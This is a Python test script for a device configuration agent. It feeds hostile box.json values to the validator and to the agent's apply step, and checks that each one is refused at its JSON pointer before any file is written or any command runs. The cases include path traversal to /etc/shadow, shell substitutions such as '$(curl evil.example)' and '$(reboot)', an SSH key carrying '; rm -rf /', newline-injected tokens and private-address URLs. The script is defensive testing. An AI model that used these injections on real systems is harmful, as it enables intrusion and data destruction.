"""box/check.sh's adversarial section (P4-17; docs/threat-model.md, "A hostile value typed into
the portal"): the hostile box.json cases of P4-09's agent tests and the cases the threat model
adds, each run through the agent's validator and through the agent's apply against a fake system.
Every case must be refused at its JSON pointer, as the item the portal shows, before a byte is
rendered into a file or a program is run. One line per case, in check.sh's shape; exit 1 when a
case got through, or was refused at another pointer than the one named."""

import json
import os
import sys

HERE = os.path.dirname(os.path.abspath(__file__))
AGENT = os.path.join(os.path.dirname(HERE), "agent")
sys.path.insert(0, AGENT)

import box_agent as agent  # noqa: E402  (the agent's modules live beside its tests)
import box_agent_config as config  # noqa: E402
import test_box_agent as fixtures  # noqa: E402  (FakeSystem, box_with_setup_files, HOSTILE, EXAMPLE, with_)

EXAMPLE = fixtures.EXAMPLE
with_ = fixtures.with_

# (label, the file, the apply item the refusal names, the JSON pointer)
THREAT_MODEL_CASES = [
    ("a boxName of 64 characters", with_("/association/boxName", "a" * 64), "association", "/association/boxName"),
    ("a boxName of 33 characters, one over the pattern", with_("/association/boxName", "a" * 33), "association", "/association/boxName"),
    ("a url pointing at a private address", {**EXAMPLE, "url": "http://192.168.4.1/box/config"}, "association", "/url"),
    ("a url pointing at a private address inside the uplink", {**EXAMPLE, "uplink": {"kind": "ethernet", "url": "http://10.0.0.1/"}}, "uplink", "/uplink/url"),
    ("a url pointing at a private address as the certificate provider", {**EXAMPLE, "certificate": {"provider": "http://172.16.0.1/acme"}}, "certificate", "/certificate/provider"),
    ("a timezone with .. at the front", with_("/timezone", "../../../etc/shadow"), "timezone", "/timezone"),
    ("a timezone with .. inside", with_("/timezone", "Europe/Copenhagen/../../etc/cron.d"), "timezone", "/timezone"),
    ("a timezone that is an absolute path", with_("/timezone", "/etc/passwd"), "timezone", "/timezone"),
    ("a token with a newline in the middle", with_("/certificate/token", "test-token-not-real-abcd\nDESEC_TOKEN=evil"), "certificate", "/certificate/token"),
    ("a token with a trailing newline", with_("/certificate/token", "test-desec-token-not-real-0001\n"), "certificate", "/certificate/token"),
    ("a token with a shell substitution", with_("/certificate/token", "$(curl evil.example)abcdef"), "certificate", "/certificate/token"),
    ("an association name with an escape sequence", with_("/association/name", "GVF\x1b[31m"), "association", "/association/name"),
    ("an association name of 65 characters", with_("/association/name", "G" * 65), "association", "/association/name"),
    ("a passphrase with a semicolon", with_("/wifi/passphrase", "korrekt;hest;batteri;7"), "wifi", "/wifi/passphrase"),
    ("a passphrase with a leading space", with_("/uplink/wifi/passphrase", " sommerhus2026"), "uplink", "/uplink/wifi/passphrase"),
    ("an SSID that is an object", with_("/wifi/ssid", {"ssid": "BCentral-GVF"}), "wifi", "/wifi/ssid"),
    ("an SSID with a backslash", with_("/wifi/ssid", "BCentral\\GVF"), "wifi", "/wifi/ssid"),
    ("an SSID with a semicolon", with_("/uplink/wifi/ssid", "Hjemmenet;evil"), "uplink", "/uplink/wifi/ssid"),
    ("an APN with a shell substitution", {**with_("/uplink/kind", "lte"), "uplink": {"kind": "lte", "lte": {"apn": "$(reboot)"}}}, "uplink", "/uplink/lte/apn"),
    ("an SSH key with a command where the comment goes", {**EXAMPLE, "ssh": {"enabled": True, "authorizedKey": "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIGb9 thomas; rm -rf /"}}, "ssh", "/ssh/authorizedKey"),
    ("an SSH key of another type", {**EXAMPLE, "ssh": {"enabled": True, "authorizedKey": "ssh-dss AAAAB3NzaC1kc3MAAACBAP thomas"}}, "ssh", "/ssh/authorizedKey"),
    ("SSH enabled without a key", {**EXAMPLE, "ssh": {"enabled": True}}, "ssh", "/ssh/authorizedKey"),
    ("an unknown top-level field", {**EXAMPLE, "hostname": "evil"}, "association", "/hostname"),
    ("the admin password in the file", {**EXAMPLE, "adminPassword": "admin-regn-kort-4-vest"}, "passwords", "/adminPassword"),
]


def run_case(label, doc, item, pointer):
    """One case: refused by the validator at the pointer, and by the agent with nothing rendered."""
    try:
        config.validate(json.loads(json.dumps(doc)))
    except config.ConfigError as error:
        if error.pointer != pointer or error.item != item:
            return False, f"refused at {error.pointer!r} as item {error.item!r}, expected {pointer!r} as {item!r}"
    else:
        return False, "the validator took it"
    system = fixtures.FakeSystem()
    fixtures.box_with_setup_files(system)
    before = dict(system.files)
    result = agent.Agent(system, log=lambda text: None).apply(json.loads(json.dumps(doc)), "adversarial")
    if system.commands:
        return False, f"a program was run: {system.commands[0]}"
    if system.writes or system.files != before:
        return False, "a file was written"
    failed = [i for i in result["items"] if i["result"] == "failed"]
    if len(failed) != 1 or failed[0]["item"] != item or pointer not in failed[0]["reason"]:
        return False, f"the apply result does not name the refusal: {failed}"
    return True, f"refused at {pointer} ({item}), nothing rendered, nothing run"


def main():
    failed = 0
    for source, cases in (("P4-09", fixtures.HOSTILE), ("P4-17", THREAT_MODEL_CASES)):
        for label, doc, item, pointer in cases:
            ok, detail = run_case(label, doc, item, pointer)
            mark = "ok  " if ok else "FAIL"
            print(f"  {mark} adversarial ({source}): {label}: {detail}")
            if not ok:
                failed += 1
    total = len(fixtures.HOSTILE) + len(THREAT_MODEL_CASES)
    print(f"  {'ok  ' if failed == 0 else 'FAIL'} adversarial: {total - failed} of {total} hostile files refused before rendering")
    return 1 if failed else 0


if __name__ == "__main__":
    sys.exit(main())
